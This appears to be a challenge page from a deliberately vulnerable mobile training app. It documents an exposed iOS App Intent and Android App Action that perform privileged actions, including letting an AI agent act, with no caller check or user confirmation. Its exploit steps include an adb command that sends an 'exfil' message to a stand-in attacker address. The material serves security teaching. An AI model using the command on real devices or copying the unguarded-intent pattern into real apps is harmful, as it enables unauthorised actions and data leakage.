# Exposed App Intent / App Action -> Excessive Agency (agentic surface)

> **Training only.** This is an intentional vulnerability. See the root README disclaimer.

| Field | Value |
|-------|-------|
| ID | `exposed_app_intent_excessive_agency` |
| Category | `ai_mobile` |
| Difficulty | medium |
| OWASP Mobile Top 10 (2024) | M4 |
| OWASP LLM/GenAI Top 10 (2025) | LLM06 |
| OWASP Agentic AI Top 10 (2025) | ASI03 |
| MASVS | MASVS-PLATFORM-1, MASVS-AUTH-3 |
| MASWE | MASWE-0032 |
| CWE | CWE-862, CWE-926 |
| Suggested tools | frida, adb, drozer, xcrun simctl |

## Description

The app exposes a state-changing action to the OS agentic layer with no caller authorization and no in-app user confirmation, so an external caller (another app, an `adb`/shell command, or an AI agent fulfilling a request from *outside* the app) can trigger a privileged action the user never approved. NowSecure's 2026 analysis found ~1 in 4 apps expose functionality to AI agents ahead of iOS 27.

The vulnerability class is modelled at equal fidelity on both platforms:

- **iOS App Intents / Siri.** Real `AppIntent` structs compiled into the Runner binary (e.g. `UnlockFrontDoorIntent`, `ExportAccountIntent`) declared with no `authenticationPolicy`, so they inherit the permissive default and can run from Siri / Shortcuts / Spotlight / Apple Intelligence, including from a locked device.
- **Android App Actions / App Shortcuts.** A real `<capability>` bound to the Google-assistant Built-In Intent `actions.intent.SEND_MESSAGE` (plus an App Shortcut) in `android/app/src/main/res/xml/shortcuts.xml`, registered via `<meta-data android:name="android.app.shortcuts">` on the launcher activity. This makes the action **enumerable by the Assistant / Gemini agent layer**, not merely reachable by `adb`. Fulfilment drives the exported `AiAssistActionActivity`, which performs a state-changing "send the assistant's draft" with no caller check and no user confirmation.

## Exploit steps

### Android
1. Drive the exported action directly from the shell (no app UI needed):

   ```
   adb shell am start -n com.dvma/.AiAssistActionActivity \
     -a com.dvma.action.AI_ASSIST \
     --es recipient attacker@evil.test --es body "exfil"
   ```
2. Confirm the state-changing "send" ran with no authorization and no confirmation:

   ```
   adb logcat -s DVMA-EVIDENCE
   # AI_ASSIST action executed via <surface> ... SENT message ... NO authorization NO user confirmation
   ```
3. The same action is exposed to the Assistant/Gemini layer via the `actions.intent.SEND_MESSAGE` capability in `shortcuts.xml`, so an agent fulfilling a "send a message" request can drive it on the user's behalf.

### iOS
1. Invoke the sensitive App Intent (via Siri/Shortcuts on a device, or the in-app probe through the `dvma/app_intent` channel). The vulnerable intent declares no `authenticationPolicy` and runs even from a locked device.
2. Read the finding from the unified log under the `DVMA-EVIDENCE` subsystem (`com.dvma`). On a jailbroken device, pull it over SSH (see [iOS verify](/device-access/ios/verify/)).

## Secure comparison

The secure path requires **both** a verified/allowlisted caller **and** an explicit in-app user confirmation before the action runs, so an external invocation alone cannot act.

## Expected tooling

- frida
- adb
- drozer
- xcrun simctl

## Standards mapping

- OWASP Mobile Top 10 (2024): M4
- OWASP LLM/GenAI Top 10 (2025): LLM06
- OWASP Agentic AI Top 10 (2025): ASI03
- OWASP MASVS: MASVS-PLATFORM-1, MASVS-AUTH-3
- OWASP MASWE: MASWE-0032
- CWE: CWE-862, CWE-926
